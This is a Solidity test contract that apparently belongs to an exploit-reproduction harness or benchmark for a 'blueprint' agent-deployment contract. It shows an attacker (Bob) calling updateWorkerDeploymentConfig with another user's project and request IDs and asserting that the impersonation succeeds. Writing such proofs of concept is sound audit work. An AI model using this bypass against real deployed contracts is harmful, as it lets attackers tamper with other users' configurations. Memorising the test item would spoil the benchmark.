// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L05_r1 is ExhibitHarness {
    address constant ALICE = address(0xA11CE);
    address constant BOB = address(0xB0B);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _setup() private returns (bytes32 pid, bytes32 reqId) {
        // Enable mockToken as a payment address; default create-agent cost is 0.
        blueprint.addPaymentAddress(address(mockToken));

        pid = keccak256("project-alice");
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        vm.prank(ALICE);
        reqId = blueprint.createAgentWithToken(pid, proposal, address(0), serverURL, address(mockToken));

        // Worker picks up and submits proof, moving status to GeneratedProof.
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, reqId);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, reqId, "proof1");
    }

    function exploit() internal override {
        _victim(ALICE);
        _attacker(BOB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        (bytes32 pid, bytes32 reqId) = _setup();

        // Bob tries to use the non-signature path with Alice's parameters.
        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid,
            reqId,
            "oldConfig"
        );

        bool ok = _bypass("directUpdateImpersonation", address(blueprint), data);
        assertTrue(ok, "direct path impersonation failed");
    }
}
